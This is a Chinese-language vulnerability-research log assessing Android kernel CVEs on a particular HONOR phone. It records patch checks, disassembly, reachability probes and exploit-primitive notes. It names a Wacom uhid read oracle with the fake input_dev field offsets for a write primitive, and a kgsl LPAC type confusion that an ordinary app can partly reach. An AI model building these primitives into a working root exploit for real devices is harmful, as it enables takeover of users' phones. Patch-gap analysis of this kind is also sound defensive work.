- shell：`add_key`、`keyctl(DESCRIBE)` 均 **EACCES**；`/proc/keys` 也拒绝
- `keyctl(JOIN_SESSION_KEYRING)` 虽能成功，但不能插入带长公共前缀的 Key，构造不出 PoC 所需的树形

所以即使 99567 有公开 root PoC，本机的 keyring 沙箱会把入口挡死；它不能作为 App/shell → root 的候选。root 自己可以触发，但 root 不需要提权。

**CVE-2026-99418（OverlayFS xattr 泄露）：**

- 修复在 6.12.117，本机未打。
- 触发需要 OverlayFS 的**可写 upperdir + FUSE lower layer**，并让 FUSE 对 `GETXATTR` 返回 `-ERANGE`。
- 本机的 overlay 都是只读 system/product 分区，lowerdir 是 ext4，不是 FUSE；`CONFIG_USER_NS=n`，App 不能自己 mount overlay。不可达。
- 注意：公告只确认泄露 4096 字节里含一个内核指针，没有确认它能稳定推导 KASLR slide；不要把它和 98499 那种已验证的 oracle 混为一谈。

**OverlayFS 其他项（99417/99419/99420/99424）：**

本机只有只读 overlay，没有可写 upperdir；`USER_NS` 未开启，App 无 `CAP_SYS_ADMIN`。99420 的 userns 挂载前提直接不成立；其余三项也依赖 copy-up/rename/unlink，均不可达。

**Panthor / PowerVR / taprio / hugetlb / ksmbd：**

- `CONFIG_DRM_PANTHOR` 未设；本机 GPU 是 Adreno（`msm_kgsl`），99480 不适用。
- `CONFIG_DRM_POWERVR` 未设；59609 不适用。
- `CONFIG_NET_SCH_TAPRIO` 未设；98797 不适用，且 qdisc 配置需要 `CAP_NET_ADMIN`。
- `CONFIG_HUGETLBFS` 未设；99506 不适用。
- `CONFIG_SMB_SERVER` 未设；99534 不适用。

**非 CVE：**

- **ZDI-CAN-33360**（BPF Local Storage 竞态 UAF）：`bpf()` 在 App 和 shell 都是 **EACCES**，无法加载/操作 BPF map。不可达。
- **ZDI-CAN-33264 / ZDI-26-999**：与 CVE-2026-99477 同一修复提交，PAGEMAP_SCAN ioctl EACCES，已在前一节判定不可达。
- 厂商驱动仍以 `msm_kgsl` 为主；`/dev/uhid` 是 shell 侧 Wacom 家族的入口。

### 10.3 第四批结论

1. **98499 已实现，排除。** 现在 Wacom 家族里剩下的未打项是 **99489、99490**：它们与 99491/98499 共用 `/dev/uhid` + Wacom 驱动入口，仍可从 shell 侧复用现有 harness，是当前最自然的下一组目标。
2. **99567 虽然有公开 root PoC，但本机不可用**：assoc_array 在本机只被 keyring 使用，而 keyring 系统调用被 seccomp/SELinux 封死。不要因为“有公开 PoC”就把它排到前面。
3. **99418 的 OverlayFS xattr 泄露同样不可达**：没有可写 overlay + FUSE lower；它也不是已确认的 KASLR oracle。
4. 99417/99419/99420/99424、99480、98797、99506、99534、ZDI-CAN-33360 均因配置、驱动或权限不可达。
5. 除已实现的 Wacom 链和此前记录的 98432（TCP 竞态）、64563（shell/procfs）外，第四批没有新的 App 可达 + 未打补丁候选。

## 11. 第五批更新（2026-11-23，新对话补充）

新增编号：CVE-2026-99507、99541、99579、99582、99583、99584；对话同时重新评估了 99567、99506、99284、98797 和 ZDI BPF 项。

### 11.1 新表

| CVE / 编号 | 修复版本 | 本机配置/补丁 | App 可达 | shell 可达 | 结论 |
|---|---|---|---|---|---|
| **CVE-2026-99567** | 6.12.118 | 未打（6.12.58） | **否**（keyctl/add_key ENOSYS） | **否**（add_key EACCES） | assoc_array 公开 root PoC；本机只被 keyring 使用，AF_ALG 也未启用；不可达 |
| CVE-2026-99284 | 6.12.117 | 未打 | 否 | 否 | `CONFIG_USER_NS=n`，XFRM netlink 拒绝 |
| CVE-2026-98797 | — | `CONFIG_NET_SCH_TAPRIO` 未设 | 否 | 否 | taprio 不存在，且需 CAP_NET_ADMIN |
| CVE-2026-99506 | 6.12.117 | `CONFIG_HUGETLBFS` 未设 | 否 | 否 | hugetlb 不在内核 |
| CVE-2026-99507 | 6.12.117 | `CONFIG_HUGETLBFS` 未设 | 否 | 否 | 同上 |
| CVE-2026-99582 | 6.12.118 | `CONFIG_IP_SCTP` 未设 | 否 | 否 | SCTP 不在内核 |
| CVE-2026-99583 | 6.12.118 | `CONFIG_IP_SCTP` 未设 | 否 | 否 | 同上 |
| **CVE-2026-99584** | 6.18.64 / 7.3.5 | **6.12 不受影响** | — | — | 漏洞代码 6.16 才引入；本机 6.12.58 没有这段代码 |
| CVE-2026-99579 | 6.12.118 | `CONFIG_TMPFS_POSIX_ACL` 未设 | 否 | 否 | F_SEAL_EXEC/ACL 绕过；配置不满足，且不是 LPE |
| CVE-2026-99541 | 6.12.117 | `CONFIG_SMB_SERVER` 未设 | 否 | 否 | ksmbd 不在内核 |
| CVE-2026-99534 | 待核 | `CONFIG_SMB_SERVER` 未设 | 否 | 否 | ksmbd 不在内核 |
| ZDI-CAN-33360 / 31417 | — | `bpf()` EACCES | 否 | 否 | 需高权限 BPF 加载 |

### 11.2 本机实测/配置证据

- `CONFIG_KEYS=y`、`CONFIG_ASSOCIATIVE_ARRAY=y`，但：
  - App：`keyctl` / `add_key` / `request_key` 全部 **ENOSYS**（seccomp）
  - shell：`add_key`、`keyctl(DESCRIBE)` **EACCES**；`/proc/keys` 拒绝
  - 对运行内核做 BL 扫描：`assoc_array_insert/delete/gc/find/iterate` 的全部调用点都在
    `__key_link_begin`、`key_link`、`key_move`、`key_unlink`、`keyring_gc`、
    `search_nested_keyrings`、`find_key_to_update`、`keyring_read`，没有 AF_ALG 或其他用户
- `CONFIG_CRYPTO_USER_API` 未启用（`CONFIG_CRYPTO_USER_API_HASH` 也未设）；AF_ALG 路径缺失
- `CONFIG_TMPFS_POSIX_ACL` 未设、`CONFIG_TMPFS_XATTR` 未设；`/proc/sys/vm/memfd_noexec` 不存在
- `CONFIG_F2FS_FS=y`，但 CVE-2026-99584 的受影响版本从 6.16 开始，6.12.58 无引入代码
- `CONFIG_IP_SCTP`、`CONFIG_HUGETLBFS`、`CONFIG_SMB_SERVER`、`CONFIG_NET_SCH_TAPRIO` 均未启用
- `CONFIG_USER_NS` 未启用；`NETLINK_XFRM` / `NETLINK_NETFILTER` / `NETLINK_GENERIC` EACCES
- `bpf()` 在 App 和 shell 都 EACCES

### 11.3 结论

CVE-2026-99567 虽然是本轮最有分量的公开 Root PoC，但本机的 keyring/AF_ALG 入口完全不可用；它不能作为本机 App/shell → root 的候选。99584 是唯一“配置存在”的新项，但代码 6.12 根本不包含，不适用。其余新增项都被配置、协议或权限挡住。

### 11.4 运行时探针（2026-11-23，batch5）

`<workspace>/reach/batch5.c`，App（`untrusted_app_27`）与 root（`u:r:ksu:s0`）各跑一次：

| 探针 | App | root | 说明 |
|---|---|---|---|
| `add_key(user)` / `keyctl(GET_KEYRING_ID,SESSION)` | ENOSYS | OK | keyring 只有 root 可用；App 被 seccomp 挡住 |
| `socket(AF_ALG, SOCK_SEQPACKET)` | EACCES | **EAFNOSUPPORT (97)** | `CONFIG_CRYPTO_USER_API` 未启用，AF_ALG 根本不存在 |
| `socket(AF_INET, SCTP)` | EPROTONOSUPPORT (93) | EPROTONOSUPPORT | `CONFIG_IP_SCTP` 未启用 |
| `mmap(MAP_HUGETLB)` | EINVAL (22) | EINVAL | `CONFIG_HUGETLBFS` 未启用 |
| `memfd_create` | OK | OK | memfd 本身可用 |
| `fcntl(F_ADD_SEALS, F_SEAL_EXEC)` | EPERM | **EPERM** | 内核/厂商未支持或拒绝 F_SEAL_EXEC；连接口都不成立 |
| `mprotect(PROT_EXEC)`（seal 失败后） | OK | OK | 没有 seal 可绕过 |
| `fsetxattr(system.posix_acl_access)` | EACCES | **EOPNOTSUPP (95)** | `CONFIG_TMPFS_POSIX_ACL`/`XATTR` 未启用 |
| `bpf(MAP_CREATE)` | EACCES | OK（root） | 普通 App/shell 不可用；ZDI 项还要求高权限 |

结论：99567 的 AF_ALG 路径在 root 下都返回 `EAFNOSUPPORT`，keyring 只有 root 能用；99582/83、99506/07、99579 的接口在**内核配置层面**就不存在；99584 是 6.16+ 代码。第五批没有新的 App/shell 可达项。


## 12. Wacom 99489/99490 本地验证补充（2026-11-23）

### 12.1 99489 读原语已跑通

- 根因修正：`wacom_probe`/`wacom_parse_and_register` 通过
  `hid_set_drvdata()/hid_get_drvdata()` 访问 `hdev->dev.driver_data`，
  实际偏移是 **0x1968**，不是 BTF 里 `hid_device.driver_data` 的 0x1e18。
  之前两次 `wacom_parse_and_register+0x1160` 的 NULL+0x2e0 panic 由此而来。
- kprobe（tracefs 实例 `lpe99489`）在 safe pen 上看到
  `sibphys="a.b/x/y"`、`sibdd=<anchor fake wacom>`、`device_type=2`；
  real pen（phys `a.b/c/d`，devtype 0x12）看到 `.` 比较返回 1，内核读取
  fake `device_type` 后走 `shared->pen` 配对，pad2 报告重定向到新 pen，
  evdev 收到 6 个事件（BTN_TOUCH / ABS_PRESSURE / SYN）。
- 结论：99489 是一个可用的 **4 字节读 oracle**（结果由 device_type 的
  PEN/DIRECT/TOUCH 位经配对侧信道观测），但本身不是写原语。

### 12.2 99490 确定性写尝试被驱动清理逻辑否定

原计划用 99489 配对把 `shared->pen` 指向新 pen，再销毁并回收其
`hid_device`，让 pad2 报告确定性地调用 `hid_input_report(fake)`。实测
`F_new_reclaimed=true` 后触发，kprobe 看到 `__hid_input_report(hid=0x0)`：
`wacom_remove_shared_data()` 会把 `shared->pen/touch` 中指向被移除设备的
指针清空（`str xzr`），所以 pen 指针无法保持悬空。99490 只能依赖原来的
两指令竞态窗口，不适合作为本机稳定写原语。

### 12.3 下一目标：99491 `shared->touch_input`

清理函数只清 pen/touch，**不清 `touch_input`（shared+0x10）**。pad 的
MUTE 路径要求 `shared->type & ~1 == 0x26`、`shared->touch_max != 0`，
然后把 `EV_SW/SW_MUTE_DEVICE` 和 SYN 事件送到悬空的 `input_dev`。
ID 表中满足条件的是 Intuos PT 系列（0x302/0x303/0x33c/0x33e，
type 0x26/0x27，touch_max 16）。写原语是 `vals` 追加：
`input_event_dispose()` 把固定 8 字节 `input_value{type,code,value}`
写到 `dev->vals + num_vals*8`，不需要 CFI 间接调用。fake input_dev
只需要 evbit（0x28）、swbit（0xc8）、sw（0x1c0）、event_lock（0x1f0）、
num_vals/max_vals/vals（0x5e0/0x5e4/0x5e8）、inhibited（0x610）等字段。

### 12.4 参考仓库（GPL-2.0-only）

`woshigenm/CVE-2026-99491-FANXIAOCHAO` 与下游
`ek/.../adapt/honor-fleet` 的 profile（g142）与本机内核
`6.12.58-android16-6-g142ddad31e60-abogki576095858-4k` 一致，符号与结构
偏移可用作事实核对。其代码为 GPL-2.0-only，本项目只提取内核符号、结构
偏移、设备类型号等事实，Rust 实现保持独立编写，不复制其代码。

## 13. 设备安全补丁基线（2026-11-23 读取）

| 项 | 值 |
|---|---|
| Android SPL | `2026-10-01` |
| vendor SPL | `2026-10-01` |
| 系统版本 | `11DLDLD117SP5C00E117`（MagicOS 11.0.0.117 SP5） |
| build 指纹 | `HONOR/MLY-AN00/HNMLY:17/HONORMLY-AN00/11DLDLD117SP5C00E117:user/release-keys` |
| vendor 指纹 | `qti/canoe/canoe:16/BQ2A.250913.001-BP2A.250605.031.A3/eng.root:user/release-keys` |
| 系统 build 日期 | 2026-11-03 21:37 CST |
| vendor build 日期 | 2026-11-03 21:24 CST |
| 内核版本串 | `6.12.58-android16-6-g142ddad31e60-abogki576095858-4k` |
| 内核 build 日期 | 2026-10-22 15:45 UTC |

注意：内核版本串仍停在 6.12.58，但内核实际构建于 2026-10，厂商很可能已 cherry-pick
部分 6.12.y 安全修复而没有改版本号。**版本号不能作为补丁是否存在的依据**；对每个候选
CVE 必须在 `kernel.elf` 中核对修复后的代码模式（边界检查、函数是否存在、结构体字段、
错误路径等），或与上游 6.12.58 / 修复 commit 做二进制/反汇编对照。

后续补丁缺口分析优先查：
1. 2026-10 Android Security Bulletin 中 kernel 组件条目；
2. Qualcomm 2026-10 安全公告中与 SM8850/6.12 相关的条目；
3. Linux 6.12.y 在 6.12.58 之后的安全修复（尤其带写原语、可从 App/shell 触发的）；
4. HONOR MagicOS 11.0.0.117 SP5 的补丁说明是否列出内核 CVE。

## 14. CVE-2026-99284 确认（2026-11-23）

### 14.1 CVE 记录

| 项 | 值 |
|---|---|
| CVE | CVE-2026-99284（Linux，PUBLISHED 2026-11-07） |
| 组件 | `net/core/skbuff.c`，`skb_zerocopy()` |
| 类型 | 共享 frag 标记丢失 → ESP 输入原地解密 → 写 root 只读文件的 page cache |
| 上游修复 | `79dc34beb1fd`（2026-10-22，Zizhen Liu） |
| 6.12 stable 修复 | `fe8477e23dd2`，进入 **6.12.117** |
| 受影响 | 3.14 起；6.12.117 之前均受影响 |
| 前置修复 | `f4c50a4034e6`（"xfrm: esp: avoid in-place decrypt on shared skb frags"） |

修复只在 `skb_zerocopy()` 末尾加两行：

```c
skb_shinfo(to)->flags |= skb_shinfo(from)->flags & SKBFL_SHARED_FRAG;
```

### 14.2 本机是否存在该修复

反汇编 `skb_zerocopy`（`ffffffc080fe9970`），函数尾是：

```
ffffffc080fe9bf4: f9406e68  ldr  x8, [x19, #0xd8]   ; to->head
ffffffc080fe9bf8: b940d669  ldr  w9, [x19, #0xd4]   ; to->end
ffffffc080fe9bfc: 2a1f03e0  mov  w0, wzr
ffffffc080fe9c00: 8b090108  add  x8, x8, x9          ; shinfo(to)
ffffffc080fe9c04: 39000916  strb w22, [x8, #0x2]    ; nr_frags = j
ffffffc080fe9c08: ... ret
```

**没有** `skb_shinfo(to)->flags |= ...` 的 load/OR/store。结论：本机
`skb_zerocopy()` 是修复前版本，CVE-2026-99284 存在。

同时确认前置修复 `f4c50a4034e6` **已在本机**：`esp_input`
（`ffffffc08115e144`）在 no-COW 快路径前有：

```
ffffffc08115e218: 39400109  ldrb w9, [x8]      ; shinfo->flags
ffffffc08115e21c: 37080089  tbnz w9, #0x1, ... ; SKBFL_SHARED_FRAG → skb_cow_data
```

所以 2026-05 的 UDP MSG_SPLICE_PAGES 原始路径已修；剩下的正是 99284 的
`skb_zerocopy()` 标记丢失变体。

### 14.3 可达性

触发链需要：带 page-cache frag 的 skb 经 `skb_zerocopy()` 复制（nfnetlink_queue
或 OVS upcall）→ 该 skb 再进入 ESP 输入 → 原地解密写入 page cache。

本机配置与权限：

- `CONFIG_NETFILTER_NETLINK_QUEUE=y`、`CONFIG_NETFILTER_XT_TARGET_NFQUEUE=y`；
- **`CONFIG_OPENVSWITCH is not set`**，OVS upcall 路径不存在；
- nfqueue 需要在 iptables 中安装 `NFQUEUE` 规则；当前 mangle 表里没有任何
  NFQUEUE 规则；
- 安装规则需要 `CAP_NET_ADMIN`；App/uid 2000 的 `CapEff=0`；
- `CONFIG_USER_NS is not set`，无法用 userns 获得 netns 内 CAP_NET_ADMIN；
- 普通 App 连 `NETLINK_NETFILTER` 都 EACCES（uid 2000/ksu 可打开 socket，
  但仍无 CAP_NET_ADMIN）。

Android `IpSecManager` 可能让 App 建立 ESP SA，但缺少 nfqueue/OVS 的
`skb_zerocopy()` 复制步骤，标记丢失不会发生。

**结论：CVE-2026-99284 在本机内核中确实存在（补丁缺失），但当前
App/shell 权限下不可达；需要能安装 NFQUEUE 规则或启用 OVS 的
CAP_NET_ADMIN 前置条件。** 它不能作为新的 App/shell 写原语。

## 15. 9P `caches_show()` 确认（2026-11-23）

### 15.1 上游修复

| 项 | 值 |
|---|---|
| 修复 commit | `2acd800de882` "9p: fix caches_show() out-of-bounds write"（2026-06-20） |
| 引入 commit | `86db0c32f16c` "9p: fix /sys/fs/9p/caches overwriting itself"（2025-09-26） |
| 6.12.y 回移 | `ca1f5490b88c`（2026-11-17，晚于本机内核构建） |
| CVE | 检索时 NVD/cve.org 未找到对应 CVE；commit 本身无 CVE 标签 |

漏洞：`fs/9p/v9fs.c` 的 `caches_show()` 用
`snprintf(buf + count, limit, ...)` 追加 cachetag，并按 snprintf 的返回值推进
`count/limit`。截断时 snprintf 返回“本应写入的长度”，`count` 会越过
PAGE_SIZE、`limit` 变负；后续循环把越界指针和超大 `size_t` 传给 snprintf，
形成 OOB write。修复改用 `sysfs_emit_at()`。

### 15.2 本机适用性

- `CONFIG_9P_FS is not set`；只有 `CONFIG_NET_9P=m`、`CONFIG_NET_9P_FD=m`
  传输层，没有 `fs/9p` 客户端。
- `kernel.elf` 中没有 `caches_show`/`v9fs` 符号；`/sys/fs/9p` 不存在；
  `/lib/modules` 等目录下找不到 9p 模块。
- 即使编译了 9P_FS，触发也需要挂载 9p 文件系统并提供 `cachetag` 挂载选项
  （`CAP_SYS_ADMIN`）；本机 `CONFIG_USER_NS` 未启用，App/shell 无此权限。

**结论：该 OOB write 在本机不存在（代码未编译），也不可达；不是候选写原语。**

## 16. 两份分享补充（2026-11-23）与本机核验

来源：
- `chatgpt.com/share/6b0368cf-42f8-83ec-a9f3-d0ae32cb1689`（Android/Qualcomm/HONOR/6.12.y 写原语交叉核对）
- `chatgpt.com/share/6b0353f9-c654-83ec-ae2f-8159b53eb385`（9 月以来无竞态/可控竞态 Android Kernel CVE 收集）

### 16.1 本机已确认“已修复/不存在”的候选

| CVE | 结论 | 本机证据 |
|---|---|---|
| CVE-2026-58825 / 58826（DMA-BUF 记账 UAF，fork/unshare） | **已修复** | `dma_buf_begin_new_exec` 存在；`dma_buf_unaccount_task` 接收 `dmabuf_info` 参数而非 `current`；`ksys_unshare` 在 `current->files` 交换后执行 `str xzr,[x20,#0xd60]`（`current->dmabuf_info=NULL`）并调用 `put_dmabuf_info` |
| CVE-2026-58845（VMA padding 整数/OOB） | **修复已存在** | `vma_pad_pages` 含 `nr_pad >= vma_pages` 的 WARN 检查；`madvise_vma_pad_pages` 含 `VM_SHARED` 拒绝路径；`copy_vma` 路径保留 VM_PAD_MASK 清理逻辑 |
| CVE-2026-99709（IPv4 frags Socket UAF） | 不可达 | `CONFIG_USER_NS` 未启用，触发依赖非特权 netns/TUN |
| CVE-2026-99320（IPv6 Raw/VRF UAF） | 不可达 | Raw socket 需 CAP_NET_RAW；App 无 |
| CVE-2026-99223（Keyring KASLR） | 不可达 | App/shell `keyctl` ENOSYS；只有 root 可用 |
| CVE-2026-99238（Tracing UAF） | 低可行 | 需要修改 tracefs 目录/模块加载卸载；App 无权限 |
| CVE-2026-58942（do_fault_around UAF） | 低优先/待核 | 与 16K VMA padding 相关；本机 `CONFIG_ARM64_4K_PAGES=y`，需单独确认修复 |
| CVE-2026-99662（GUP-fast OOB） | 低优先 | 典型调用方 OrangeFS；本机未启用 |
| CVE-2026-98181（DRM GUD） | 低优先 | 需要恶意 USB 显示设备及 DRM GUD |

### 16.2 CVE-2026-99707：存在，但触发被内存碎片挡住

- 修复 `d9d621ad49a9`（6.12）在 `collapse_file()` 的 `out_unlock` 路径、`folio_unlock/folio_put` 之前增加 `try_to_unmap_flush()`。
- 本机 `hpage_collapse_scan_file` 的 `out_unlock`（`ffffffc0806a6148`）顺序是：
  `folio_unlock` → 引用计数递减 → `__folio_put` → 到 `ffffffc0806a6210` 才 `try_to_unmap_flush()`。
  **修复缺失，CVE-2026-99707 存在。**
- 配置匹配：`CONFIG_TRANSPARENT_HUGEPAGE=y`、`MADVISE=y`、`READ_ONLY_THP_FOR_FS=y`、`MEMFD_CREATE=y`、4K 页。
- 但实际触发第一步就失败：`memfd_create + mmap + madvise(MADV_COLLAPSE)` 返回 `ENOMEM`（`SCAN_ALLOC_HUGE_PAGE_FAIL`）。
  - `/proc/buddyinfo`：Normal zone 最高只有 order-4/5 的空闲块，order-9 为 0；
  - `/proc/pagetypeinfo`：Movable 迁移类型最高 order-3；order-9/10 只在 `Isolate` 区；
  - `drop_caches + compact_memory`、释放 512MB anon/shmem 后仍无法形成 order-9；
  - root 与 App 结果相同。
- 结论：**代码漏洞存在且入口无权限检查，但本机内存布局使 `alloc_charge_folio()` 无法拿到 2MB 连续 folio，当前不可触发。** 需要在 fresh boot 后立即复测 order-9/`MADV_COLLAPSE`，或找到能释放/整理出 order-9 的方法。

### 16.3 仍待核验的候选

| CVE | 方向 | 下一步 |
|---|---|---|
| CVE-2026-58827 / 58828 | DMA-BUF 竞态 UAF，App 可通过 dma-buf ioctl 触达 | 核对 Android 修复 `769fa413`、`6642375b`、`b597ddd5` 等是否在本机；若无，评估竞态可控性 |
| CVE-2026-58942 | `do_fault_around` 16K padding UAF | 继续确认 `vma_off >= nr_data_pages` 早退检查是否存在 |
| CVE-2026-99707 | khugepaged stale TLB → 页级 UAF 写 | 重启后立即测 `MADV_COLLAPSE`/order-9；若可行，构造良性页复用验证 |

### 16.4 CVE-2026-99707 fresh-boot 复测（2026-11-23）

按计划重启设备后，在 uptime 122 秒时立即运行 `thp_probe2`：

- `/proc/buddyinfo`：`Normal` zone 为
  `621 1011 1911 1285 326 424 53 1 0 0 0` —— order-8/9 仍为 0；
- `MADV_COLLAPSE` 对 anon、memfd、双映射、short range 仍全部返回
  `ENOMEM`（`SCAN_ALLOC_HUGE_PAGE_FAIL`）；
- `AnonHugePages`/`ShmemPmdMapped` 始终为 0，`THPeligible` 为 0。

结论：**fresh boot 也无法提供 order-9 连续 folio**；本机 Normal zone 在启动
早期就已经碎片化，高阶层块只在厂商 `Isolate` 区。`CONFIG_TRANSPARENT_HUGEPAGE`
虽然开启，但运行时 `enabled/shmem_enabled` 均为 `[never]`，且
`alloc_charge_folio()` 拿不到 2MB folio。CVE-2026-99707 在本机**代码存在但
不可触发**，不属于可用的新写原语。

（已清理临时 `post-fs-data.d` 脚本，避免影响后续启动。）

### 16.5 CVE-2026-58942 复核结果

反汇编确认 `do_fault_around()` 的修复**已存在**：

```
ffffffc0800fd8e0: ldr  x10, [x0, #0x50]   ; vma->vm_pgoff
ffffffc0800fd8e8: sub  x20, x9, x10        ; vma_off
ffffffc0800fd8ec: bl   vma_data_pages
ffffffc0800fd8f4: cmp  x20, x0            ; vma_off vs nr_data_pages
ffffffc0800fd8f8: b.hs 0xffffffc0800fd47c ; 落在 padding → 跳过 fault-around
```

这正是 `vma_off >= nr_data_pages` 早退检查。加上 58845 的
`vma_pad_pages`/`VM_SHARED` 检查也已确认，Android 11 月这批 VMA padding
相关修复在本机均已回移。

### 16.6 本批候选结论

- 58825/58826/58827/58828：DMA-BUF 修复链已在本机；
- 58845/58942：VMA padding 与 fault-around 修复已在本机；
- 99707：代码漏洞存在，但 fresh boot 仍无 order-9，本机不可触发；
- 其余：配置/权限不可达。
- **本批分享没有留下可用的新写原语。** 下一方向需要转向其他入口
  （App 可达的 `/dev/kgsl-3d0`、binder、vendor dma-heap）或更新公开源。

### 16.7 Qualcomm kgsl 复核（2026-11-23）

App 可打开 `/dev/kgsl-3d0`（0666），`msm_kgsl.ko` 已加载，模块未 strip。

**CVE-2026-25291（kgsl shmem 竞态）**

- 修复 commit：CodeLinaro graphics-kernel `c6c74d05`
  "kgsl: Fix shmem race conditions in allocation and cleanup paths"；
- 根因：`shmem_get_folio -> kgsl_shmem_fill_page` 与分配路径同时修改
  `memdesc->shmem_page_list`，修复把 `memdesc->lock` 从 spinlock 改为 mutex，
  并在 fill_page/cleanup 中加锁；
- 本机模块：`kgsl_iommu_set_svm_region` 仍用 `_raw_spin_lock`（relocation
  明确指向 `_raw_spin_lock`/`_raw_spin_unlock`），**修复缺失**；
- 但 `kgsl_register_shmem_callback` 在本模块是单条 `ret`（stub），模块中
  没有 `kgsl_shmem_fill_page` / `kgsl_shmem_alloc_pages` 符号，也没有
  `android_rvh_shmem_get_folio` 的 tracepoint 引用；内核虽有该 hook，但
  kgsl 没注册回调。**该竞态的触发路径在本模块未启用**，目前不可达。

**CVE-2026-57545（draw object 类型混淆）**

- 公告：处理错误类型的 draw object 时内存破坏；
- 分享给出的修复 `874311dc` 在 graphics-kernel 项目中返回 404，需换
  CodeLinaro 项目/分支定位；
- 下一步：定位修复 diff，核对 `kgsl_drawobj`/`kgsl_command_object` 的
  类型校验在本模块是否存在；这是 kgsl 入口中不依赖 shmem callback 的
  候选。

### 16.8 当前判断

kgsl 是 App 可达的真实攻击面，但 25291 的触发链在本模块被 stub 关闭；
57545 仍需定位修复并核对。当前没有已确认可触发的 kgsl 写原语。

### 16.9 CVE-2026-57545：kgsl LPAC 路径缺 is_cmdobj 检查（修复缺失）

`adreno_hwsched_work` 中内联的 `get_active_cmdobj_lpac()`（模块偏移
`0x6fa60`–`0x6fb84`）：

```
6fa94: ldr  x24, [x27, #-0x8]!   ; drawobj = obj->drawobj
6fa98: ldr  x1,  [x24, #0x8]     ; drawobj->context
6faa0: ldrb w8,  [x1, #0xcb]     ; context->flags
6faa4: tbz  w8,  #0x5, loop      ; 只检查 LPAC，未检查 drawobj->type
...
6faf4: ldr  w8,  [x0, #0x20]!    ; kref_get_unless_zero(&drawobj->refcount)
...
6fb78: add  x8,  x19, #0x38      ; &((struct kgsl_drawobj_cmd *)drawobj)->priv
6fb7c: mov  w9,  #0x10           ; CMDOBJ_FAULT
6fb80: stset x9, [x8]            ; 直接写 bit4
```

对比非 LPAC 的 `get_active_cmdobj()`（`0x72374`）：

```
72374: ldrb w8, [x28, #0x10]     ; drawobj->type
72378: tbz  w8, #0x0, 0x72360    ; if (!(type & CMDOBJ_TYPE)) continue
```

非 LPAC 路径有 `is_cmdobj` 检查，LPAC 路径没有。若 LPAC 上下文在
`hwsched->cmd_list` 中是 sync/marker/timeline/bind 等非 cmd drawobj，
`stset` 会按 `kgsl_drawobj_cmd` 布局写到 `drawobj+0x38`，造成越界/错误字段
的位写入。对应 CVE-2026-57545 的“processing draw objects of incorrect type”。

触发条件还需要：
1. 用户态可创建的 LPAC 上下文（`KGSL_CONTEXT_LPAC`，0x20000000）；
2. 该 LPAC 上下文在 hwsched cmd_list 中有非 cmd drawobj，且
   `consumed != retired`；
3. 触发 IOMMU page fault，使 `adreno_hwsched_work` 走到
   `get_active_cmdobj_lpac()`。

本机模块修复缺失已确认；下一步核对用户态是否能构造 1+2，以及 fault 路径
是否可达。

### 16.10 LPAC 上下文 App 可达性实测（2026-11-23）

`<workspace>/reach/kgsl_lpac_probe.c`，以
普通 App（uid 10301）运行：

```
normal-context  flags=0x00100012 r=0 id=30
lpac-context    flags=0x20100012 r=0 id=30
lpac-only-flags flags=0x20000000 r=-1 errno=22
```

`/sys/class/kgsl/kgsl-3d0/lpac` 为 1。说明 **untrusted_app 可以直接创建 LPAC
上下文**（flags = PREAMBLE|NO_GMEM_ALLOC|TYPE_GL|LPAC），不需要 root。

结合 `kgsl_ioctl_submit_commands` 的 `KGSL_DRAWOBJ_SYNC` 路径，App 可以：
1. 创建 LPAC 上下文（实测成功）；
2. 在该上下文提交 syncobj（`kgsl_drawobj_sync_create`），进入 hwsched cmd_list；
3. 触发 IOMMU page fault，使 `adreno_hwsched_work` 的内联
   `get_active_cmdobj_lpac()` 选中该 syncobj。

`struct kgsl_drawobj` base 大小为 0x38；`stset` 写到 `drawobj+0x38`：
- syncobj：`synclist` 指针（bit4 翻转）；
- timelineobj：`timelines` 指针；
- bindobj：`state` 字段。

即这是一个 **App 可达的、对 drawobj 首字段/指针的 bit4 置位写原语**，
修复 CVE-2026-57545 在本机模块缺失。剩余风险点是 GPU fault 触发本身
（可能触发 GPU reset/panic），需要单独设计可控验证。

### 16.11 LPAC + syncobj 提交实测（无 GPU fault）

`<workspace>/reach/kgsl_sync_probe.c`，普通
App（uid 10301）：

```
lpac create r=0 errno=0 id=30
syncobj-no-syncpoint  r=0 errno=0 Success ts_out=0
syncobj-ts-0          r=0 errno=0 Success ts_out=0
syncobj-ts-1          r=-1 errno=22 Invalid argument
destroy r=0 errno=0 Success
```

说明 App 可以在 LPAC 上下文提交纯 syncobj（`KGSL_DRAWOBJ_SYNC=0x400`），
无 IB、无 fault、无 GPU 命令执行；时间戳 1 被拒绝是因为超出当前上下文
时间戳。于是 CVE-2026-57545 的前两步（LPAC 上下文 + syncobj 进入 hwsched
队列）均已在普通 App 权限下打通。

剩余关键点：让该 syncobj 在 IOMMU page fault 时仍处于
`consumed != retired` 的活动状态，并触发 `adreno_hwsched_work` 的 LPAC
分支。该步骤涉及 GPU fault/reset，风险高于本轮探针。

### 16.12 bind 对象路径探针（无 fault）

`kgsl_bind_probe.c` 使用旧 `SPARSE_VIRT_ALLOC`（0x52）返回 `ENOTTY`；改用
`GPUOBJ_ALLOC`（0x45）后：

```
child sparse-phys  r=0 id=2 flags_out=0xc0000
target sparse-vbo  r=0 id=3 flags_out=0x4000c0000
aux bind           r=-1 errno=22 EINVAL
```

`flags_out` 没有保留 `KGSL_MEMFLAGS_SPARSE_VIRT (1<<30)`，说明 2022 分支的
UAPI/flag 定义与 2026 `msm_kgsl.ko` 不完全一致，或该驱动的 sparse VBO 需要
其他 flag/上下文条件；`kgsl_sharedmem_create_bind_op()` 因此返回 EINVAL。

**结论：bind 对象路径尚未打通**；目前确认可用的用户态非 cmd drawobj 仍是
syncobj（16.11 已成功提交）。若继续 bind 路线，需要找到与
`6.12.58-android16-6-gfb6f5b872254` 模块匹配的 graphics-kernel 分支/UAPI，
确认 sparse VBO 的正确 flags 与 bind range 要求。

### 16.13 bind 路径的结论：不进 hwsched cmd_list，不能验证 LPAC 路径

修正探针的 `rangeslist` 指针（AUX bind 的 `rangeslist` 应直接指向
`kgsl_gpumem_bind_range` 数组，而不是 `kgsl_gpumem_bind_ranges` 容器）后：

```
lpac create r=0 id=26
child sparse-phys id=2
target sparse-vbo id=3
aux bind r=0 Success timestamp=1
```

AUX bind 本身已可在 LPAC 上下文成功提交。但深入源码/反汇编确认：
`drawqueue_retire_bindobj()` 在**上下文 drawqueue** 中处理 bind 对象
（STATE_START → `kgsl_sharedmem_bind_ranges()` → STATE_DONE → pop），
不会调用 `hwsched_sendcmd()`，因此 bind 对象**不会进入
`hwsched->cmd_list`**；`get_active_cmdobj_lpac()` 遍历的正是这个 list，
永远看不到 bind 对象。**bind 良性路线不能验证 LPAC 类型混淆。**
